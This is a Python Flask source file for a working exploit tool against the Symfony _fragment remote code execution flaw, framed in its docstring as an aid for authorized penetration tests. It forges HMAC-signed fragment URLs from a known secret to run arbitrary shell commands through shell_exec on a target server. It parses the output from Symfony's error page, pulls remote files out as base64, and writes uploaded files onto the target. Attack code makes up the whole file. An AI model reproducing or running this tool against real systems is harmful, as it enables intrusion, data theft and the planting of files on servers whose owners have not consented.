#!/usr/bin/env python3
"""Symfony _fragment RCE - Interactive Web Interface
A web-based terminal for exploiting Symfony _fragment vulnerability during authorized pentests.
"""

import argparse
import json
import hashlib
import hmac
import base64
import os
import re
import sys
import urllib.parse as up

import requests
import urllib3
from flask import Flask, request, jsonify, Response

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

app = Flask(__name__)
CONFIG = {}


# --- HMAC / URL forging (from exploit.py) ---

def compute_hmac(secret, data, algo):
    algo_func = getattr(hashlib, algo)
    token = hmac.new(secret.encode(), data.encode(), algo_func).digest()
    return base64.b64encode(token)


def build_url_with_hash(url, internal_url, secret, algo, **infos):
    infos_encoded = up.quote_plus(up.urlencode(infos))
    query_string = f'?_path={infos_encoded}'
    to_sign = f'{internal_url}{query_string}'
    _hash = compute_hmac(secret, to_sign, algo)
    quoted_hash = up.quote(_hash).replace('/', '%2F')
    return f'{url}{query_string}&_hash={quoted_hash}'


def parse_symfony_output(html):
    """Extract command output from Symfony's error page.

    shell_exec returns a string, not a Response object, so Symfony wraps it in
    a 500 error: "The controller must return a response (<output> given)."
    This function extracts <output> from that page.
    """
    # Try the <title> tag first — it contains the raw text without HTML markup
    m = re.search(
        r'The controller must return a response \((.+?) given\)\.',
        html,
        re.DOTALL,
    )
    if m:
        return m.group(1).strip()
    return html


# --- Helper ---

def rce_exec(cmd, phpsessid=''):
    """Execute a command on the target via the Symfony _fragment RCE and return
    (parsed_output, forged_url, status_code) or raise an exception."""
    method = CONFIG.get('method', 1)
    func = CONFIG.get('function', 'shell_exec')

    if method != 1:
        raise ValueError(f'Method {method} not yet supported in web UI')

    forged_url = build_url_with_hash(
        CONFIG['url'], CONFIG['internal_url'], CONFIG['secret'], CONFIG['algo'],
        _controller=func,
        cmd=cmd,
    )

    cookies = {}
    if phpsessid:
        cookies['PHPSESSID'] = phpsessid

    resp = requests.get(
        forged_url,
        cookies=cookies,
        verify=False,
        timeout=60,
        headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; rv:78.0) Gecko/20100101 Firefox/78.0'},
    )
    output = parse_symfony_output(resp.text)
    return output, forged_url, resp.status_code


# --- Flask routes ---

@app.route('/')
def index():
    return HTML_PAGE


@app.route('/api/config')
def get_config():
    """Return config info (without the secret) for display in the UI."""
    return jsonify({
        'url': CONFIG.get('url', ''),
        'algo': CONFIG.get('algo', 'sha256'),
        'method': CONFIG.get('method', 1),
        'function': CONFIG.get('function', 'shell_exec'),
    })


@app.route('/api/exec', methods=['POST'])
def exec_cmd():
    data = request.get_json()
    cmd = data.get('cmd', '').strip()
    phpsessid = data.get('phpsessid', '').strip()

    if not cmd:
        return jsonify({'error': 'No command provided'}), 400

    try:
        output, forged_url, status_code = rce_exec(cmd, phpsessid)
        return jsonify({
            'output': output,
            'url': forged_url,
            'status_code': status_code,
        })
    except requests.exceptions.Timeout:
        return jsonify({'error': 'Request timed out'}), 504
    except requests.exceptions.RequestException as exc:
        return jsonify({'error': str(exc)}), 502
    except ValueError as exc:
        return jsonify({'error': str(exc)}), 400


@app.route('/api/download', methods=['POST'])
def download_file():
    """Download a file from the target by base64-encoding it remotely."""
    data = request.get_json()
    remote_path = data.get('path', '').strip()
    phpsessid = data.get('phpsessid', '').strip()

    if not remote_path:
        return jsonify({'error': 'No file path provided'}), 400

    try:
        # base64 encode the file on the target to safely transfer binary data
        output, forged_url, status_code = rce_exec(
            f'base64 {remote_path} 2>&1', phpsessid
        )

        # Check for errors (file not found, permission denied, etc.)
        if 'No such file' in output or 'Permission denied' in output or 'Is a directory' in output:
            return jsonify({'error': output, 'url': forged_url}), 400

        # Decode the base64 content
        try:
            clean_b64 = output.replace('\n', '').replace('\r', '').strip()
            file_bytes = base64.b64decode(clean_b64)
        except Exception:
            return jsonify({'error': 'Failed to decode base64 output — file may be too large or binary output was corrupted', 'url': forged_url}), 500

        filename = os.path.basename(remote_path)
        return Response(
            file_bytes,
            mimetype='application/octet-stream',
            headers={'Content-Disposition': f'attachment; filename="{filename}"'},
        )
    except requests.exceptions.Timeout:
        return jsonify({'error': 'Request timed out — file may be too large'}), 504
    except requests.exceptions.RequestException as exc:
        return jsonify({'error': str(exc)}), 502


@app.route('/api/upload', methods=['POST'])
def upload_file():
    """Upload a file to the target by base64-decoding it remotely.

    Receives the file as base64 in JSON and writes it via:
      echo <base64> | base64 -d > /path/to/file
    Large files are written in chunks to avoid URL length limits.
    """
    data = request.get_json()
    remote_path = data.get('path', '').strip()
    file_b64 = data.get('data', '').strip()
    phpsessid = data.get('phpsessid', '').strip()

    if not remote_path or not file_b64:
        return jsonify({'error': 'Missing path or file data'}), 400

    # Max chunk size for base64 data in a URL (~4000 chars to stay safe with URL length)
    CHUNK_SIZE = 4000

    try:
        chunks = [file_b64[i:i+CHUNK_SIZE] for i in range(0, len(file_b64), CHUNK_SIZE)]

        if len(chunks) == 1:
            # Small file — single command
            cmd = f'echo {chunks[0]} | base64 -d > {remote_path}'
            output, forged_url, status_code = rce_exec(cmd, phpsessid)
        else:
            # Large file — write in chunks using append
            # First chunk: overwrite (>)
            cmd = f'echo {chunks[0]} > {remote_path}.b64tmp'
            output, forged_url, status_code = rce_exec(cmd, phpsessid)

            # Remaining chunks: append (>>)
            for chunk in chunks[1:]:
                cmd = f'echo {chunk} >> {remote_path}.b64tmp'
                rce_exec(cmd, phpsessid)

            # Decode the reassembled base64 file
            cmd = f'base64 -d {remote_path}.b64tmp > {remote_path} && rm {remote_path}.b64tmp'
            output, forged_url, status_code = rce_exec(cmd, phpsessid)

        # Verify the file was written
        verify_output, _, _ = rce_exec(f'ls -la {remote_path} 2>&1', phpsessid)

        return jsonify({
            'output': f'File uploaded to {remote_path}\n{verify_output}',
            'url': forged_url,
            'status_code': status_code,
        })
    except requests.exceptions.Timeout:
        return jsonify({'error': 'Request timed out during upload'}), 504
    except requests.exceptions.RequestException as exc:
        return jsonify({'error': str(exc)}), 502


# --- Inline HTML/CSS/JS ---

HTML_PAGE = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Symfony Fragment RCE</title>
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; }
  body {
    background: #0d1117; color: #c9d1d9; font-family: 'Cascadia Code', 'Fira Code', 'Consolas', monospace;
    display: flex; flex-direction: column; height: 100vh;
  }
  /* Header */
  .header {
    background: #161b22; border-bottom: 1px solid #30363d; padding: 12px 20px;
    display: flex; align-items: center; gap: 16px; flex-wrap: wrap;
  }
  .header .logo { color: #58a6ff; font-weight: bold; font-size: 14px; white-space: nowrap; }
  .badge {
    background: #1f2937; border: 1px solid #30363d; border-radius: 4px;
    padding: 2px 8px; font-size: 11px; color: #8b949e;
  }
  .badge span { color: #58a6ff; }
  /* Cookie bar */
  .cookie-bar {
    background: #161b22; border-bottom: 1px solid #30363d; padding: 8px 20px;
    display: flex; align-items: center; gap: 10px;
  }
  .cookie-bar label { color: #8b949e; font-size: 12px; white-space: nowrap; }
  .cookie-bar input {
    flex: 1; max-width: 420px; background: #0d1117; border: 1px solid #30363d;
    color: #c9d1d9; padding: 5px 10px; border-radius: 4px; font-family: inherit; font-size: 12px;
  }
  .cookie-bar input:focus { outline: none; border-color: #58a6ff; }
  .btn {
    background: #21262d; border: 1px solid #30363d; color: #c9d1d9;
    padding: 5px 12px; border-radius: 4px; cursor: pointer; font-size: 12px; font-family: inherit;
  }
  .btn:hover { background: #30363d; }
  .btn-danger { border-color: #f85149; color: #f85149; }
  .btn-danger:hover { background: #f8514922; }
  .btn-blue { border-color: #58a6ff; color: #58a6ff; }
  .btn-blue:hover { background: #58a6ff22; }
  .btn-green { border-color: #3fb950; color: #3fb950; }
  .btn-green:hover { background: #3fb95022; }
  /* File transfer bar */
  .transfer-bar {
    background: #161b22; border-bottom: 1px solid #30363d; padding: 8px 20px;
    display: flex; align-items: center; gap: 10px; flex-wrap: wrap;
  }
  .transfer-bar label { color: #8b949e; font-size: 12px; white-space: nowrap; }
  .transfer-bar input[type="text"] {
    flex: 1; max-width: 400px; background: #0d1117; border: 1px solid #30363d;
    color: #c9d1d9; padding: 5px 10px; border-radius: 4px; font-family: inherit; font-size: 12px;
  }
  .transfer-bar input[type="text"]:focus { outline: none; border-color: #58a6ff; }
  .transfer-bar input[type="file"] { display: none; }
  .transfer-sep { color: #30363d; margin: 0 4px; }
  /* Terminal */
  .terminal {
    flex: 1; overflow-y: auto; padding: 16px 20px; scroll-behavior: smooth;
  }
  .terminal::-webkit-scrollbar { width: 8px; }
  .terminal::-webkit-scrollbar-track { background: #0d1117; }
  .terminal::-webkit-scrollbar-thumb { background: #30363d; border-radius: 4px; }
  .entry { margin-bottom: 12px; }
  .entry .cmd-line { color: #58a6ff; }
  .entry .cmd-line::before { content: '$ '; color: #3fb950; }
  .entry .output {
    white-space: pre-wrap; word-break: break-all; color: #c9d1d9;
    margin-top: 4px; line-height: 1.4;
  }
  .entry .meta {
    margin-top: 4px; font-size: 11px; color: #484f58;
    overflow: hidden; text-overflow: ellipsis; white-space: nowrap; cursor: pointer;
  }
  .entry .meta:hover { color: #8b949e; }
  .entry .error { color: #f85149; }
  .entry .status-ok { color: #3fb950; }
  .entry .status-err { color: #f85149; }
  /* Input line */
  .input-bar {
    background: #161b22; border-top: 1px solid #30363d; padding: 10px 20px;
    display: flex; align-items: center; gap: 8px;
  }
  .input-bar .prompt { color: #3fb950; font-size: 14px; white-space: nowrap; }
  .input-bar input {
    flex: 1; background: transparent; border: none; color: #c9d1d9;
    font-family: inherit; font-size: 14px; outline: none; caret-color: #58a6ff;
  }
  .spinner {
    width: 14px; height: 14px; border: 2px solid #30363d; border-top-color: #58a6ff;
    border-radius: 50%; animation: spin .6s linear infinite;
  }
  @keyframes spin { to { transform: rotate(360deg); } }
  .welcome { color: #8b949e; margin-bottom: 16px; line-height: 1.5; }
  .welcome b { color: #58a6ff; }
</style>
</head>
<body>

<div class="header">
  <div class="logo">&#9760; Symfony Fragment RCE</div>
  <div id="badges"></div>
</div>

<div class="cookie-bar">
  <label for="phpsessid">PHPSESSID:</label>
  <input type="text" id="phpsessid" placeholder="Paste your PHPSESSID cookie here" autocomplete="off" spellcheck="false">
  <button class="btn btn-danger" onclick="clearTerminal()">Clear</button>
</div>

<div class="transfer-bar">
  <label>&#128229; Download:</label>
  <input type="text" id="dl-path" placeholder="/remote/path/to/file" autocomplete="off" spellcheck="false">
  <button class="btn btn-blue" onclick="downloadFile()">Download</button>
  <span class="transfer-sep">|</span>
  <label>&#128228; Upload:</label>
  <input type="file" id="ul-file">
  <button class="btn btn-green" onclick="document.getElementById('ul-file').click()">Choose file</button>
  <span id="ul-filename" style="color:#8b949e;font-size:12px"></span>
  <input type="text" id="ul-path" placeholder="/remote/dest/path" autocomplete="off" spellcheck="false">
  <button class="btn btn-green" onclick="uploadFile()">Upload</button>
</div>

<div class="terminal" id="terminal">
  <div class="welcome">
    Welcome to <b>Symfony Fragment RCE</b> interactive shell.<br>
    Set your <b>PHPSESSID</b> above, then type commands below.<br>
    Use <b>&#8593;/&#8595;</b> for command history.<br>
    Use the <b>Download/Upload</b> bar for file transfers (via base64 encoding).
  </div>
</div>

<div class="input-bar">
  <span class="prompt">$</span>
  <input type="text" id="cmd" placeholder="Type a command..." autocomplete="off" spellcheck="false" autofocus>
  <div id="spinner" class="spinner" style="display:none"></div>
</div>

<script>
const terminal = document.getElementById('terminal');
const cmdInput = document.getElementById('cmd');
const phpsessidInput = document.getElementById('phpsessid');
const spinner = document.getElementById('spinner');

// Persist PHPSESSID in localStorage
phpsessidInput.value = localStorage.getItem('phpsessid') || '';
phpsessidInput.addEventListener('input', () => {
  localStorage.setItem('phpsessid', phpsessidInput.value);
});

// Command history
let history = JSON.parse(localStorage.getItem('cmd_history') || '[]');
let histIdx = history.length;

// Load config badges
fetch('/api/config').then(r => r.json()).then(cfg => {
  const b = document.getElementById('badges');
  b.innerHTML = `
    <span class="badge">Target: <span>${esc(cfg.url)}</span></span>
    <span class="badge">Method: <span>${cfg.method}</span></span>
    <span class="badge">Algo: <span>${cfg.algo}</span></span>
    <span class="badge">Func: <span>${esc(cfg.function)}</span></span>
  `;
});

cmdInput.addEventListener('keydown', async (e) => {
  if (e.key === 'Enter') {
    const cmd = cmdInput.value.trim();
    if (!cmd) return;
    history.push(cmd);
    if (history.length > 200) history = history.slice(-200);
    localStorage.setItem('cmd_history', JSON.stringify(history));
    histIdx = history.length;
    cmdInput.value = '';
    await execCmd(cmd);
  } else if (e.key === 'ArrowUp') {
    e.preventDefault();
    if (histIdx > 0) { histIdx--; cmdInput.value = history[histIdx]; }
  } else if (e.key === 'ArrowDown') {
    e.preventDefault();
    if (histIdx < history.length - 1) { histIdx++; cmdInput.value = history[histIdx]; }
    else { histIdx = history.length; cmdInput.value = ''; }
  }
});

async function execCmd(cmd) {
  const entry = document.createElement('div');
  entry.className = 'entry';
  entry.innerHTML = `<div class="cmd-line">${esc(cmd)}</div>`;
  terminal.appendChild(entry);
  scroll();

  spinner.style.display = 'block';
  cmdInput.disabled = true;

  try {
    const resp = await fetch('/api/exec', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ cmd, phpsessid: phpsessidInput.value.trim() }),
    });
    const data = await resp.json();

    if (data.error) {
      entry.innerHTML += `<div class="output error">${esc(data.error)}</div>`;
    } else {
      const statusClass = data.status_code === 200 ? 'status-ok' : 'status-err';
      entry.innerHTML += `<div class="output">${esc(data.output)}</div>`;
      entry.innerHTML += `<div class="meta" title="Click to copy URL" onclick="copyText(this.dataset.url)" data-url="${escAttr(data.url)}">[${data.status_code}] ${esc(data.url)}</div>`;
    }
  } catch (err) {
    entry.innerHTML += `<div class="output error">Network error: ${esc(err.message)}</div>`;
  }

  spinner.style.display = 'none';
  cmdInput.disabled = false;
  cmdInput.focus();
  scroll();
}

function clearTerminal() {
  terminal.innerHTML = '';
}

function scroll() {
  terminal.scrollTop = terminal.scrollHeight;
}

function esc(s) {
  const d = document.createElement('div');
  d.textContent = s;
  return d.innerHTML;
}

function escAttr(s) {
  return s.replace(/&/g,'&amp;').replace(/"/g,'&quot;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

function copyText(text) {
  navigator.clipboard.writeText(text).catch(() => {});
}

// --- File transfer ---

// Show selected filename
document.getElementById('ul-file').addEventListener('change', (e) => {
  const name = e.target.files[0]?.name || '';
  document.getElementById('ul-filename').textContent = name;
  // Auto-fill destination path if empty
  const dest = document.getElementById('ul-path');
  if (!dest.value && name) dest.value = '/tmp/' + name;
});

async function downloadFile() {
  const remotePath = document.getElementById('dl-path').value.trim();
  if (!remotePath) { alert('Enter a remote file path to download'); return; }

  const entry = document.createElement('div');
  entry.className = 'entry';
  entry.innerHTML = `<div class="cmd-line">download ${esc(remotePath)}</div>`;
  terminal.appendChild(entry);
  scroll();
  spinner.style.display = 'block';

  try {
    const resp = await fetch('/api/download', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ path: remotePath, phpsessid: phpsessidInput.value.trim() }),
    });

    if (!resp.ok) {
      const err = await resp.json();
      entry.innerHTML += `<div class="output error">${esc(err.error)}</div>`;
    } else {
      // Trigger browser download
      const blob = await resp.blob();
      const filename = remotePath.split('/').pop() || 'download';
      const a = document.createElement('a');
      a.href = URL.createObjectURL(blob);
      a.download = filename;
      a.click();
      URL.revokeObjectURL(a.href);
      entry.innerHTML += `<div class="output" style="color:#3fb950">File downloaded: ${esc(filename)} (${blob.size} bytes)</div>`;
    }
  } catch (err) {
    entry.innerHTML += `<div class="output error">Network error: ${esc(err.message)}</div>`;
  }

  spinner.style.display = 'none';
  scroll();
}

async function uploadFile() {
  const fileInput = document.getElementById('ul-file');
  const remotePath = document.getElementById('ul-path').value.trim();
  const file = fileInput.files[0];

  if (!file) { alert('Choose a file first'); return; }
  if (!remotePath) { alert('Enter a remote destination path'); return; }

  const entry = document.createElement('div');
  entry.className = 'entry';
  entry.innerHTML = `<div class="cmd-line">upload ${esc(file.name)} &#8594; ${esc(remotePath)}</div>`;
  terminal.appendChild(entry);
  scroll();
  spinner.style.display = 'block';
  cmdInput.disabled = true;

  try {
    // Read file as base64
    const b64 = await new Promise((resolve, reject) => {
      const reader = new FileReader();
      reader.onload = () => resolve(reader.result.split(',')[1]);
      reader.onerror = reject;
      reader.readAsDataURL(file);
    });

    const resp = await fetch('/api/upload', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ path: remotePath, data: b64, phpsessid: phpsessidInput.value.trim() }),
    });
    const data = await resp.json();

    if (data.error) {
      entry.innerHTML += `<div class="output error">${esc(data.error)}</div>`;
    } else {
      entry.innerHTML += `<div class="output" style="color:#3fb950">${esc(data.output)}</div>`;
    }
  } catch (err) {
    entry.innerHTML += `<div class="output error">Network error: ${esc(err.message)}</div>`;
  }

  spinner.style.display = 'none';
  cmdInput.disabled = false;
  cmdInput.focus();
  scroll();
}
</script>
</body>
</html>
"""


# --- Main ---

def load_config(path):
    if not os.path.isfile(path):
        print(f'[!] Config file not found: {path}')
        print(f'    Copy config.json.example to config.json and fill in your target values.')
        sys.exit(1)
    with open(path) as fh:
        cfg = json.load(fh)
    for key in ('url', 'internal_url', 'secret', 'algo'):
        if key not in cfg:
            print(f'[!] Missing required key in config: {key}')
            sys.exit(1)
    cfg.setdefault('method', 1)
    cfg.setdefault('function', 'shell_exec')
    return cfg


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='Symfony Fragment RCE - Web Interface')
    parser.add_argument('--config', default='config.json', help='Path to config file (default: config.json)')
    parser.add_argument('--port', type=int, default=5000, help='Port to listen on (default: 5000)')
    parser.add_argument('--host', default='127.0.0.1', help='Host to bind to (default: 127.0.0.1)')
    args = parser.parse_args()

    CONFIG = load_config(args.config)

    print(f'[*] Target: {CONFIG["url"]}')
    print(f'[*] Method: {CONFIG["method"]} | Algo: {CONFIG["algo"]} | Function: {CONFIG["function"]}')
    print(f'[*] Starting web UI on http://{args.host}:{args.port}')
    app.run(host=args.host, port=args.port, debug=False)
